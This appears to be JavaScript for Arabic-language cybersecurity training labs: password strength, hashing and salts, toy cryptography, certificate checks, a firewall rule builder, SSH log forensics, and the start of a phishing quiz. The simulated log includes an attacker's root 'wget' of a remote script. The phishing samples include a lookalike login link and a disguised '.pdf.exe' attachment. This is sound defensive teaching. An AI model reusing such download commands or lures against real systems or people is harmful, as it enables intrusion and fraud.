(function(){
"use strict";
var L=window.LABS=window.LABS||{},U=window.U;
function esc(s){return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;");}
function rnd(a,b){return a+Math.floor(Math.random()*(b-a+1));}

/* ---------- SHA-256 (sync, UTF-8) ---------- */
var K=[0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
function sha256(str){var b=Array.from(new TextEncoder().encode(str)),l=b.length*8;b.push(0x80);while(b.length%64!==56)b.push(0);for(var i=7;i>=0;i--)b.push(Math.floor(l/Math.pow(2,i*8))&255);
 var H=[0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19],w=new Array(64);
 function r(x,n){return (x>>>n)|(x<<(32-n));}
 for(var o=0;o<b.length;o+=64){for(var t=0;t<16;t++)w[t]=(b[o+t*4]<<24)|(b[o+t*4+1]<<16)|(b[o+t*4+2]<<8)|b[o+t*4+3];
  for(t=16;t<64;t++){var s0=r(w[t-15],7)^r(w[t-15],18)^(w[t-15]>>>3),s1=r(w[t-2],17)^r(w[t-2],19)^(w[t-2]>>>10);w[t]=(w[t-16]+s0+w[t-7]+s1)|0;}
  var a=H[0],c=H[1],d=H[2],e=H[3],f=H[4],g=H[5],h=H[6],k=H[7];
  for(t=0;t<64;t++){var S1=r(f,6)^r(f,11)^r(f,25),ch=(f&g)^(~f&h),T1=(k+S1+ch+K[t]+w[t])|0,S0=r(a,2)^r(a,13)^r(a,22),mj=(a&c)^(a&d)^(c&d),T2=(S0+mj)|0;k=h;h=g;g=f;f=(e+T1)|0;e=d;d=c;c=a;a=(T1+T2)|0;}
  H[0]=(H[0]+a)|0;H[1]=(H[1]+c)|0;H[2]=(H[2]+d)|0;H[3]=(H[3]+e)|0;H[4]=(H[4]+f)|0;H[5]=(H[5]+g)|0;H[6]=(H[6]+h)|0;H[7]=(H[7]+k)|0;}
 return H.map(function(x){return ("00000000"+(x>>>0).toString(16)).slice(-8);}).join("");}
U.sha256=sha256;

/* ================= CIA / risk ================= */
var RISK=[["موظف ترك حاسوبه مفتوحاً وقرأ زميل رواتب الجميع","c",2,2],["فيروس الفدية شفّر ملفات الخادم","a",3,3],["شخص عدّل أسعار الفواتير في قاعدة البيانات خلسة","i",2,3],["انقطاع الكهرباء أوقف الخادم ساعتين بلا UPS","a",3,2],["تسريب كلمات سر الزبائن على الإنترنت","c",2,3],["رسالة مزوّرة باسم المدير غيّرت حساب الدفع","i",2,3],["هجوم إغراق DDoS أسقط موقع الشركة","a",2,2],["كاميرا مراقبة بكلمة السر الافتراضية تبث للعموم","c",3,2]];
L.cia=function(el){U.lab(el,"صنّف الحادثة: أي ركن أصابت؟");var i=0,right=0;var q=U.el("div","box idea",null,el);
 var seg=U.seg(el,[["c","🔒 السرية"],["i","✍ السلامة"],["a","⚡ التوفر"]],"",function(v){test(v);},"pick");var fb=U.el("div","note",null,el),mat=U.el("div","riskmat",null,el),placed=[];
 function load(){q.innerHTML="<p><b>"+(i+1)+"/"+RISK.length+"</b> — "+RISK[i][0]+"</p>";seg.set("");}
 function test(v){var r=RISK[i];if(v===r[1]){right++;placed.push(r);fb.textContent="✓ صحيح.";fb.style.color="var(--ok)";draw();U.emit("cia",{right:right});setTimeout(function(){i++;if(i<RISK.length)load();else{q.innerHTML="<p>🎉 انتهت الحالات: "+right+" صحيحة. لاحظ في المصفوفة: الأحمر أولاً.</p>";}},900);}
  else{fb.textContent={c:"السرية: هل اطلع عليها من لا يحق له؟",i:"السلامة: هل تغيرت البيانات دون إذن؟",a:"التوفر: هل توقفت الخدمة عن أصحابها؟"}[r[1]]+" ← فكّر مرة أخرى.";fb.style.color="var(--warn)";}}
 function draw(){var h='<div class="rm"><span class="ax">الأثر ←</span>';for(var y=3;y>=1;y--){for(var x=1;x<=3;x++){var s=x*y,c=s>=6?"#E24B4A":s>=3?"#EF9F27":"#639922",items=placed.filter(function(p){return p[2]===x&&p[3]===y;});h+='<div class="rc" style="background:'+c+'33;border-color:'+c+'">'+items.map(function(p){return '<span title="'+p[0]+'">'+{c:"🔒",i:"✍",a:"⚡"}[p[1]]+'</span>';}).join("")+'</div>';}}
  mat.innerHTML=h+'<span class="ax2">← الاحتمال</span></div>';}
 load();draw();U.emit("cia",{right:0});};

/* ================= password strength ================= */
var COMMON=["123456","password","123456789","12345678","qwerty","111111","abc123","admin","admin123","letmein","welcome","iloveyou","000000","1q2w3e4r","password1","qwerty123","dragon","football","monkey","sunshine","syria","latakia","p@ssw0rd","123123","aa123456"];
L.pwd=function(el){U.lab(el,"قوة كلمة السر: كم سنة يحتاج المهاجم؟");
 var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.width="100%";inp.placeholder="اكتب كلمة سر تجريبية (لا تكتب كلمة سرك الحقيقية)";el.appendChild(inp);
 var meter=U.el("div","pmeter","<i></i>",el),cards=U.cards(el,[["e","الإنتروبيا"],["on","هجوم عبر الإنترنت (100/ث)"],["off","هجوم على هاش مسروق (10 مليار/ث)"]]),why=U.el("ul",null,null,el);
 var row=U.el("div","seg",null,el),gen=U.el("button","btn primary","🎲 ولّد عبارة سر",row);gen.type="button";
 var WORDS=["شمس","جبل","قهوة","بحر","كتاب","نافذة","زيتون","قطار","غيمة","مفتاح","ليمون","سفينة","حديقة","نجمة","وادي","قلم","طاحونة","فانوس","برتقال","صخرة"],st={tried:0};
 function fmtT(s){if(s<1)return "أقل من ثانية";var u=[[31536000*1e6,"مليون سنة"],[31536000*1000,"ألف سنة"],[31536000,"سنة"],[86400,"يوم"],[3600,"ساعة"],[60,"دقيقة"],[1,"ثانية"]];for(var i=0;i<u.length;i++)if(s>=u[i][0]){var v=s/u[i][0];return (v>=1e6?"أكثر من مليون":Math.round(v).toLocaleString("en"))+" "+u[i][1];}return "";}
 function calc(){var p=inp.value,notes=[],pool=0;if(/[a-z]/.test(p))pool+=26;if(/[A-Z]/.test(p))pool+=26;if(/[0-9]/.test(p))pool+=10;if(/[^A-Za-z0-9؀-ۿ ]/.test(p))pool+=33;if(/[؀-ۿ]/.test(p))pool+=36;if(/ /.test(p))pool+=1;
  var len=Array.from(p).length,e=len*Math.log2(Math.max(pool,1)),low=p.toLowerCase();
  if(COMMON.indexOf(low)>=0||COMMON.indexOf(low.replace(/[0-9!]+$/,""))>=0){e=Math.min(e,8);notes.push("❌ ضمن أشهر كلمات السر المسرّبة: تُكسر في أول محاولات.");}
  if(/(.)\1\1/.test(p)){e-=8;notes.push("⚠ تكرار نفس الحرف.");}
  if(/(19|20)\d\d/.test(p)){e-=10;notes.push("⚠ فيها سنة: المهاجمون يجربون التواريخ أولاً.");}
  if(/(qwer|asdf|zxcv|1234|abcd)/i.test(p)){e-=10;notes.push("⚠ تسلسل لوحة مفاتيح.");}
  if(/^[A-Z][a-z]+[0-9]+[!@#]?$/.test(p)){e-=10;notes.push("⚠ النمط الكلاسيكي: كلمة بحرف كبير + أرقام + رمز. القواميس تحتويه.");}
  e=Math.max(0,e);if(len&&len<12)notes.push("💡 الطول أهم من التعقيد: اجعلها 14 حرفاً أو أكثر.");if(len>=16&&e>=70)notes.push("✓ ممتازة. احفظها في مدير كلمات سر، ولا تكررها في موقعين.");
  var g=Math.pow(2,e)/2;cards.set("e",Math.round(e)+" بت",e<40?"var(--bad)":e<65?"var(--warn)":"var(--ok)");cards.set("on",fmtT(g/100));cards.set("off",fmtT(g/1e10),e<50?"var(--bad)":"");
  var pct=Math.min(100,e/90*100);meter.firstChild.style.width=pct+"%";meter.firstChild.style.background=e<40?"var(--bad)":e<65?"var(--warn)":"var(--ok)";why.innerHTML=notes.map(function(n){return "<li>"+n+"</li>";}).join("");
  st.tried++;if(e>=75)st.strong=1;if(COMMON.indexOf(low)>=0)st.weak=1;U.emit("pwd",st);}
 inp.oninput=calc;gen.onclick=function(){var a=new Uint32Array(5);(window.crypto||window.msCrypto).getRandomValues(a);inp.value=Array.from(a).map(function(x){return WORDS[x%WORDS.length];}).join("-")+"-"+(a[0]%90+10);st.gen=1;calc();};
 inp.value="Latakia2024!";calc();st.tried=0;U.emit("pwd",{tried:0});};

/* ================= hashing / salt ================= */
L.hash=function(el){U.lab(el,"الهاش والملح: لماذا لا تُخزّن كلمات السر كما هي؟");
 var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.width="100%";inp.value="password";el.appendChild(inp);
 var salt=U.checks(el,[{id:"salt",label:"أضف ملحاً عشوائياً (salt) قبل الهاش",value:false}],upd);var sv="";
 var out=U.el("div","code",null,el),diff=U.el("div","note",null,el),rt=U.el("div","box",null,el);var prev=null,st={};
 var TABLE={};COMMON.forEach(function(w){TABLE[sha256(w)]=w;});
 function bits(a,b){var n=0;for(var i=0;i<a.length;i++){var x=parseInt(a[i],16)^parseInt(b[i],16);while(x){n+=x&1;x>>=1;}}return n;}
 function upd(){var useS=salt.v("salt");if(useS&&!sv){var a=new Uint8Array(8);crypto.getRandomValues(a);sv=Array.from(a).map(function(x){return ("0"+x.toString(16)).slice(-2);}).join("");}if(!useS)sv="";
  var h=sha256(sv+inp.value);out.textContent=(useS?"salt = "+sv+"\n":"")+"SHA-256("+(useS?"salt + ":"")+JSON.stringify(inp.value)+") =\n"+h;
  if(prev&&prev!==h){var b=bits(prev,h);diff.innerHTML="🌪 تأثير الانهيار: تغيّر <b>"+b+"</b> بتاً من 256 (≈"+Math.round(b/2.56)+"%) بتغيير صغير في الدخل.";if(b>90)st.aval=1;}
  prev=h;var hit=TABLE[h];rt.innerHTML=hit?"<h4>🔓 وجدها المهاجم في «جدول قوس قزح»</h4><p>هذا الهاش محسوب مسبقاً لكلمة <b dir=\"ltr\">"+esc(hit)+"</b>. لو سُرقت قاعدة بياناتك لانكشفت فوراً.</p>":"<h4>🔒 غير موجود في الجدول</h4><p>"+(useS?"الملح جعل الهاش فريداً، فالجداول المحسوبة مسبقاً بلا فائدة، حتى لو كانت الكلمة شائعة.":"ليست ضمن الكلمات الشائعة المحسوبة مسبقاً.")+"</p>";
  rt.className="box "+(hit?"warn":"learn");if(hit)st.found=1;if(useS&&COMMON.indexOf(inp.value)>=0)st.saved=1;U.emit("hash",st);}
 inp.oninput=upd;upd();U.el("p","cap","في الأنظمة الحقيقية نستخدم خوارزميات بطيئة عمداً مثل bcrypt أو Argon2، لا SHA-256 وحده؛ لأن البطء يقتل محاولات التخمين.",el);};
var COMMON2=COMMON;

/* ================= crypto playground ================= */
L.cryptoplay=function(el){U.lab(el,"ملعب التشفير");var tab=U.seg(el,[["caesar","قيصر وكسره"],["dh","تبادل المفاتيح (ألوان)"],["rsa","المفتاح العام RSA"]],"caesar",draw,"tab");var box=U.el("div",null,null,el),st={};
 var AR="ابتثجحخدذرزسشصضطظعغفقكلمنهوي";
 function caesar(s,k){return Array.from(s).map(function(c){var i=AR.indexOf(c);return i<0?c:AR[(i+k+AR.length*10)%AR.length];}).join("");}
 function draw(t){t=t||tab.value;box.innerHTML="";st[t]=1;U.emit("cryptoplay",st);
  if(t==="caesar"){var msg="الاجتماع غدا في المخزن",k=rnd(3,20),ct=caesar(msg,k);U.el("p",null,"رسالة اعترضناها مشفّرة بإزاحة الحروف. حرّك المزلاج حتى تصبح مقروءة:",box);U.el("div","code",ct,box).dir="rtl";
   var c=U.controls(box,[{id:"k",label:"الإزاحة",min:0,max:27,value:0}],function(){o.textContent=caesar(ct,-c.v("k"));if(c.v("k")===k){f.innerHTML="✓ كسرتها بتجربة 28 احتمالاً فقط! لهذا التشفير الحقيقي يحتاج مفتاحاً بمئات البتات: AES-256 فيه 2<sup>256</sup> احتمالاً.";f.style.color="var(--ok)";st.cracked=1;U.emit("cryptoplay",st);}});var o=U.el("div","code",ct,box),f=U.el("div","note",null,box);o.dir="rtl";}
  if(t==="dh"){U.el("p",null,"كيف يتفق طرفان على سر مشترك والمتنصت يرى كل شيء؟ بالخلط الذي لا يُعكس:",box);
   var a=U.controls(box,[{id:"a",label:"لون أحمد السري",min:0,max:360,value:20},{id:"b",label:"لون بشرى السري",min:0,max:360,value:200}],dd);var sv=U.svg(box,640,180);
   function mix(h1,h2){return "hsl("+((h1+h2)/2%360)+",65%,55%)";}
   function dd(){var A=a.v("a"),B=a.v("b"),P=120,sw=function(x,y,c,t){return '<rect x="'+(x-34)+'" y="'+(y-22)+'" width="68" height="44" rx="10" fill="'+c+'"/>'+U.txt(x,y+40,t,{anchor:"middle",size:11});};
    var pa="hsl("+((P+A)/2)+",65%,55%)",pb="hsl("+((P+B)/2)+",65%,55%)",s1="hsl("+(((P+B)/2+A)/2)+",65%,55%)";
    sv.innerHTML=sw(60,40,"hsl("+P+",65%,55%)","اللون العام")+sw(200,40,"hsl("+A+",65%,55%)","سر أحمد")+sw(440,40,"hsl("+B+",65%,55%)","سر بشرى")+sw(200,120,pa,"أحمد يرسل")+sw(440,120,pb,"بشرى ترسل")+sw(320,40,"#444","المتنصت يرى العام والمرسَل فقط")+sw(580,120,s1,"السر المشترك ✓");}dd();
   U.el("p","cap","كلاهما يخلط لون الآخر المُرسَل مع سره، فيصلان لنفس اللون النهائي. المتنصت لا يستطيع «فصل» الألوان. في الواقع الخلط عملية رياضية (أسس بمقياس) يصعب عكسها.",box);}
  if(t==="rsa"){var P=[[61,53],[17,11],[47,59]][rnd(0,2)],p=P[0],q=P[1],n=p*q,ph=(p-1)*(q-1),e=17;while(gcd(e,ph)!==1)e+=2;var d=inv(e,ph);
   box.innerHTML='<p>المفتاح العام <code dir="ltr">(n='+n+', e='+e+')</code> ينشره الجميع. المفتاح الخاص <code dir="ltr">d='+d+'</code> لا يعرفه إلا صاحبه.</p>';
   var m=U.controls(box,[{id:"m",label:"رسالة (رقم)",min:2,max:Math.min(n-1,200),value:42}],function(){go();});var o=U.el("div","code",null,box);o.dir="ltr";
   function go(){var M=m.v("m"),C=pw(M,e,n),D=pw(C,d,n);o.textContent="تشفير بالعام:  c = m^e mod n = "+M+"^"+e+" mod "+n+" = "+C+"\nفك بالخاص:    m = c^d mod n = "+C+"^"+d+" mod "+n+" = "+D+(D===M?"  ✓":"");st.rsa=1;U.emit("cryptoplay",st);}go();
   U.el("p","cap","لكسره يجب تحليل n إلى عامليه. مع "+n+" سهل، لكن مع رقم من 617 خانة (RSA-2048) يحتاج آلاف السنين.",box);}}
 function gcd(a,b){return b?gcd(b,a%b):a;}function inv(a,m){var t=0,nt=1,r=m,nr=a;while(nr){var qq=Math.floor(r/nr),x=t-qq*nt;t=nt;nt=x;x=r-qq*nr;r=nr;nr=x;}return (t+m)%m;}
 function pw(b,e,m){var r=1;b%=m;while(e>0){if(e&1)r=r*b%m;b=b*b%m;e>>=1;}return r;}
 draw();};

/* ================= certificate inspector ================= */
var CERTS=[{url:"https://bank-sy.com",cn:"bank-sy.com",iss:"DigiCert TLS RSA",to:"2027-08-01",chain:true,ans:"ok"},{url:"https://mail.company.sy",cn:"mail.company.sy",iss:"Let's Encrypt R11",to:"2026-11-02",chain:true,ans:"exp"},{url:"https://paypa1-secure.com",cn:"paypa1-secure.com",iss:"Let's Encrypt R10",to:"2027-01-20",chain:true,ans:"phish"},{url:"https://intranet.local",cn:"intranet.local",iss:"intranet.local",to:"2030-01-01",chain:false,self:true,ans:"self"},{url:"https://shop.example.com",cn:"www.other-site.com",iss:"Sectigo RSA",to:"2027-03-03",chain:true,ans:"name"},{url:"https://portal.ministry.sy",cn:"portal.ministry.sy",iss:"Unknown Intermediate CA",to:"2027-05-05",chain:false,ans:"chain"}];
var VERD=[["ok","✓ سليمة"],["exp","منتهية الصلاحية"],["name","الاسم لا يطابق"],["self","موقّعة ذاتياً"],["chain","سلسلة ناقصة"],["phish","سليمة تقنياً لكن الموقع مزيّف"]];
L.cert=function(el){U.lab(el,"افحص الشهادة: هل تثق بهذا الموقع؟");var i=0,right=0,card=U.el("div","certcard",null,el);var seg=U.seg(el,VERD,"",function(v){test(v);},"v");var fb=U.el("div","note",null,el);
 var EXP={ok:"كل شيء مطابق: الاسم، التاريخ، والجهة الموقّعة معروفة.",exp:"تاريخ الانتهاء مضى (اليوم 2026-12-10). المتصفح سيحذر. الحل: تجديد الشهادة (certbot renew).",name:"الشهادة صادرة لموقع آخر. إما خطأ إعداد أو اعتراض للاتصال.",self:"الجهة الموقّعة هي الموقع نفسه. مقبول داخلياً فقط إذا وزّعت شهادتك على أجهزة الموظفين، وإلا فهو بلا ثقة.",chain:"الجهة الوسيطة غير معروفة للمتصفح: الخادم لم يرسل الشهادة الوسيطة (fullchain).",phish:"القفل لا يعني أن الموقع صادق! paypa1 بالرقم 1 بدل حرف l. الشهادة تثبت فقط أنك تكلم صاحب هذا الاسم."};
 function load(){var c=CERTS[i];card.innerHTML='<div class="addr" dir="ltr">🔒 '+c.url+'</div><table class="t" dir="ltr"><tr><th>Issued to (CN)</th><td>'+c.cn+'</td></tr><tr><th>Issued by</th><td>'+c.iss+'</td></tr><tr><th>Valid until</th><td>'+c.to+'</td></tr><tr><th>Chain</th><td>'+(c.self?"Self-signed":c.chain?"Root CA ✓ trusted":"Intermediate ✗ not found")+'</td></tr></table><p class="cap">'+(i+1)+' / '+CERTS.length+'</p>';seg.set("");fb.textContent="";}
 function test(v){var c=CERTS[i];if(v===c.ans){right++;fb.textContent="✓ "+EXP[c.ans];fb.style.color="var(--ok)";U.emit("cert",{right:right});setTimeout(function(){i=(i+1)%CERTS.length;load();},2600);}else{fb.textContent="✗ دقق في الحقول: الاسم مقابل العنوان، التاريخ، الجهة الموقّعة.";fb.style.color="var(--warn)";}}
 load();U.emit("cert",{right:0});};

/* ================= firewall rule builder ================= */
var PKTS=[["زائر من الإنترنت يفتح الموقع","203.0.113.7",443,"tcp","allow"],["زائر يفتح الموقع بـ HTTP","198.51.100.9",80,"tcp","allow"],["مدير الشبكة يدخل SSH من المكتب","192.168.1.25",22,"tcp","allow"],["مجهول من الإنترنت يحاول SSH","45.33.12.8",22,"tcp","deny"],["محاولة دخول قاعدة البيانات من الإنترنت","91.200.1.4",3306,"tcp","deny"],["برنامج الكاميرات من الداخل على 3306","192.168.1.40",3306,"tcp","allow"],["مسح منافذ على 23 (Telnet)","185.10.10.10",23,"tcp","deny"],["طلب DNS من الداخل","192.168.1.30",53,"udp","deny"]];
function inNet(ip,cidr){if(cidr==="any")return true;var p=cidr.split("/"),b=+(p[1]||32),a=ip.split(".").map(Number),c=p[0].split(".").map(Number);if(c.length!==4)return false;var A=((a[0]<<24)|(a[1]<<16)|(a[2]<<8)|a[3])>>>0,C=((c[0]<<24)|(c[1]<<16)|(c[2]<<8)|c[3])>>>0,m=b?(~0<<(32-b))>>>0:0;return (A&m)===(C&m);}
L.fw=function(el){U.lab(el,"ابنِ جدار الخادم: القواعد تُقرأ من الأعلى، وأول تطابق يفوز");
 U.el("p","cap","الخادم يقدم موقعاً (80 و 443)، و SSH للإدارة من شبكة المكتب 192.168.1.0/24 فقط، وقاعدة بيانات MySQL (3306) للأجهزة الداخلية فقط. كل ما عدا ذلك يُمنع.",el);
 var rules=[["allow","tcp","any","443"]],pol=U.seg(el,[["accept","السياسة الافتراضية: اسمح"],["drop","السياسة الافتراضية: امنع"]],"accept",eval_,"pol");
 var tb=U.el("div",null,null,el),add=U.el("div","fwadd",null,el);
 function sel(opts){var s=document.createElement("select");s.className="dbin";s.style.minWidth="80px";opts.forEach(function(o){var x=document.createElement("option");x.value=o[0];x.textContent=o[1];s.appendChild(x);});add.appendChild(s);return s;}
 var sa=sel([["allow","اسمح"],["deny","امنع"]]),sp=sel([["tcp","TCP"],["udp","UDP"]]),ss=document.createElement("input");ss.className="dbin";ss.dir="ltr";ss.value="any";ss.style.minWidth="140px";add.appendChild(ss);var sd=document.createElement("input");sd.className="dbin";sd.dir="ltr";sd.value="80";sd.style.minWidth="70px";add.appendChild(sd);var ab=U.el("button","btn primary","➕ أضف قاعدة",add);ab.type="button";
 ab.onclick=function(){if(ss.value!=="any"&&!/^\d+\.\d+\.\d+\.\d+(\/\d+)?$/.test(ss.value.trim()))return;rules.push([sa.value,sp.value,ss.value.trim(),sd.value.trim()]);draw();};
 var res=U.el("div",null,null,el),cmd=U.el("div","code",null,el),st={};
 function draw(){tb.innerHTML='<table class="t" dir="ltr"><tr><th>#</th><th>action</th><th>proto</th><th>from</th><th>port</th><th></th></tr>'+rules.map(function(r,i){return '<tr><td>'+(i+1)+'</td><td style="color:'+(r[0]==="allow"?"var(--ok)":"var(--bad)")+'">'+r[0]+'</td><td>'+r[1]+'</td><td>'+r[2]+'</td><td>'+r[3]+'</td><td><button type="button" data-u="'+i+'">↑</button><button type="button" data-d="'+i+'">✕</button></td></tr>';}).join("")+'</table>';
  tb.querySelectorAll("[data-u]").forEach(function(b){b.onclick=function(){var i=+b.dataset.u;if(i>0){var t=rules[i];rules[i]=rules[i-1];rules[i-1]=t;draw();}};});tb.querySelectorAll("[data-d]").forEach(function(b){b.onclick=function(){rules.splice(+b.dataset.d,1);draw();};});eval_();}
 function eval_(){var ok=0;var h='<table class="t"><tr><th>الحركة</th><th>المتوقع</th><th>النتيجة</th><th>القاعدة</th></tr>';
  PKTS.forEach(function(p){var hit=-1,act=pol.value==="accept"?"allow":"deny";for(var i=0;i<rules.length;i++){var r=rules[i];if(r[1]===p[3]&&inNet(p[1],r[2])&&(r[3]==="any"||+r[3]===p[2])){hit=i;act=r[0];break;}}
   var good=act===p[4];if(good)ok++;h+='<tr class="'+(good?"jm":"jl")+'"><td>'+p[0]+' <small dir="ltr">'+p[1]+':'+p[2]+'/'+p[3]+'</small></td><td>'+(p[4]==="allow"?"✓ يمر":"⛔ يُمنع")+'</td><td>'+(act==="allow"?"✓ مر":"⛔ مُنع")+'</td><td>'+(hit>=0?"#"+(hit+1):"الافتراضية")+'</td></tr>';});
  res.innerHTML=h+'</table><p class="note" style="color:'+(ok===PKTS.length?"var(--ok)":"var(--warn)")+'">'+ok+' / '+PKTS.length+' صحيحة'+(ok===PKTS.length?" 🎉 جدار محكم!":"")+'</p>';
  cmd.textContent="# المكافئ في ufw على لينكس:\nsudo ufw default "+(pol.value==="accept"?"allow":"deny")+" incoming\n"+rules.map(function(r){return "sudo ufw "+r[0]+" "+(r[2]==="any"?"":"from "+r[2]+" to any ")+"port "+r[3]+" proto "+r[1];}).join("\n")+"\nsudo ufw enable";
  st.ok=ok;st.all=ok===PKTS.length;st.drop=pol.value==="drop";U.emit("fw",st);}
 draw();};

/* ================= log hunt ================= */
function genLog(){var L=[],t=new Date(2026,11,9,1,58,0),ips=["91.240.118.172","45.95.147.231","185.224.128.84"],users=["root","admin","test","ubuntu","oracle","pi","user","support"];
 function ts(){t=new Date(t.getTime()+rnd(1,25)*1000);var m=["Dec"][0];return m+" "+String(t.getDate()).padStart(2," ")+" "+[t.getHours(),t.getMinutes(),t.getSeconds()].map(function(x){return String(x).padStart(2,"0");}).join(":");}
 var ans={fails:0,ip:ips[0],user:"support",first:""},cnt={};
 for(var i=0;i<26;i++){var ip=i<4?ips[1]:i<6?ips[2]:ips[0],u=users[rnd(0,users.length-1)];if(i%5===0)L.push(ts()+" srv-01 sshd[2"+rnd(100,999)+"]: Accepted publickey for samer from 192.168.1.25 port "+rnd(40000,60000)+" ssh2");
  L.push(ts()+" srv-01 sshd[3"+rnd(100,999)+"]: Failed password for "+(Math.random()<0.4?"invalid user ":"")+u+" from "+ip+" port "+rnd(30000,65000)+" ssh2");ans.fails++;cnt[ip]=(cnt[ip]||0)+1;
  if(i%7===3)L.push(ts()+" srv-01 CRON[4"+rnd(100,999)+"]: pam_unix(cron:session): session opened for user root");}
 for(var j=0;j<4;j++){L.push(ts()+" srv-01 sshd[3"+rnd(100,999)+"]: Failed password for support from "+ips[0]+" port "+rnd(30000,65000)+" ssh2");ans.fails++;cnt[ips[0]]++;}
 var tt=ts();ans.first=tt.split(" ").pop();L.push(tt+" srv-01 sshd[3999]: Accepted password for support from "+ips[0]+" port 51515 ssh2");L.push(ts()+" srv-01 sudo:  support : TTY=pts/1 ; PWD=/home/support ; USER=root ; COMMAND=/usr/bin/wget http://"+ips[0]+"/x.sh");
 ans.ipn=cnt[ips[0]];return {lines:L,ans:ans};}
L.loghunt=function(el){U.lab(el,"صيد في السجلات: ماذا حدث ليلة أمس على الخادم؟");var g=genLog();
 var f=document.createElement("input");f.className="dbin";f.dir="ltr";f.placeholder="فلتر: اكتب نصاً مثل Failed أو Accepted أو عنوان IP";f.style.width="100%";el.appendChild(f);
 var info=U.el("p","cap",null,el),box=U.el("div","code logbox",null,el);
 function show(){var v=f.value.trim(),re=null;try{re=v?new RegExp(v,"i"):null;}catch(e){}var ls=g.lines.filter(function(l){return !re||re.test(l);});info.textContent=ls.length+" سطر من "+g.lines.length;box.innerHTML=ls.map(function(l){var c=/Failed/.test(l)?"lf":/Accepted password/.test(l)?"la":/sudo/.test(l)?"ls":"";return '<div class="'+c+'">'+esc(l)+'</div>';}).join("");U.emit("loghunt",{filtered:!!v});}
 f.oninput=show;show();
 var Q=[["كم محاولة دخول فاشلة (Failed password) إجمالاً؟",String(g.ans.fails)],["أي عنوان IP يملك أكثر محاولات فاشلة؟",g.ans.ip],["أي حساب نجح المهاجم في دخوله بكلمة سر؟",g.ans.user],["في أي ساعة (hh:mm:ss) نجح الاختراق؟",g.ans.first]],ok={},cntOk=0;
 var qs=U.el("div","sqltasks",'<h4>أسئلة التحقيق</h4>',el);
 Q.forEach(function(q,i){var r=U.el("div","sqltask",'<i>'+(i+1)+'</i><span>'+q[0]+'</span>',qs);var inp=document.createElement("input");inp.className="dbin";inp.dir="ltr";inp.style.minWidth="140px";r.appendChild(inp);inp.onchange=inp.onkeyup=function(){if(!ok[i]&&inp.value.trim()===q[1]){ok[i]=1;cntOk++;r.classList.add("ok");r.querySelector("i").textContent="✓";U.emit("loghunt",{answered:cntOk});}};});
 U.el("div","box warn",'<h4>والآن؟</h4><p>نجاح دخول بعد عشرات الإخفاقات من نفس العنوان، ثم تحميل سكربت بصلاحيات root: الخادم مخترق. افصله عن الشبكة، احفظ السجلات، وابدأ خطة الاستجابة للحوادث. والوقاية: مفاتيح SSH بدل كلمات السر، و fail2ban.</p>',el);
 U.emit("loghunt",{answered:0});};

/* ================= phishing ================= */
var MAILS=[{from:"قسم الدعم الفني <support@micr0soft-help.com>",subj:"⚠ حسابك سيُغلق خلال 24 ساعة",body:'<p>عزيزي المستخدم،</p><p>استقبالنا نشاطاً غير عادي. <span data-f="urg">يجب التحقق فوراً وإلا سيتم إيقاف بريدك نهائياً.</span></p><p><span data-f="link" class="fakelink" title="http://micr0soft-help.com.verify-login.ru/auth">اضغط هنا للتحقق من حسابك</span></p><p><span data-f="gen">فريق الدعم</span></p>',flags:{from:"النطاق micr0soft بصفر بدل o، وليس نطاق الشركة.",urg:"ضغط زمني وتهديد: أشهر حيلة لمنعك من التفكير.",link:"الرابط الحقيقي (مرّر فوقه) ينتهي بـ .ru: لا علاقة له بالشركة.",gen:"توقيع وتحية عامّان بلا اسمك."},phish:true},
 {from:"المحاسبة <accounts@company.sy>",subj:"فاتورة شهر تشرين الثاني",body:'<p>مرحباً فادي،</p><p>مرفق فاتورة الصيانة كما اتفقنا في اجتماع الأحد.</p><p><span data-f="att" class="att">📎 invoice_nov.pdf.exe</span></p><p><span data-f="req">الرجاء تحويل المبلغ اليوم إلى الحساب الجديد لأن حسابنا القديم مجمّد.</span></p><p>نور — المحاسبة</p>',flags:{att:"امتداد مزدوج: يبدو PDF لكنه برنامج exe!",req:"تغيير حساب الدفع عبر البريد: احتيال كلاسيكي. تحقق هاتفياً دائماً.",from:"المرسل يبدو داخلياً، لكن عنوان الرد قد يكون مختلفاً. افحص الترويسة."},need:["att","req"],phish:true},
 {from:"سامر — تقنية المعلومات <samer@company.sy>",subj:"صيانة مجدولة للخادم يوم الجمعة",body:'<p>مرحباً جميعاً،</p><p>سيتوقف الخادم SRV-01 يوم الجمعة من 8 إلى 10 صباحاً للتحديثات. لا داعي لأي إجراء منكم.</p><p>للاستفسار اتصلوا بي على التحويلة 214.</p><p>سامر</p>',flags:{},phish:false}];
L.phish=function(el){U.lab(el,"محقق البريد: اضغط على كل علامة مشبوهة، ثم احكم");var i=0,found={},score=0;
 var mail=U.el("div","mailcard",null,el),row=U.el("div","seg",null,el),bp=U.el("button","btn","🎣 تصيّد",row),bs=U.el("button","btn","✓ سليمة",row);bp.type=bs.type="button";var fb=U.el("div","note",null,el),fl=U.el("ul",null,null,el);
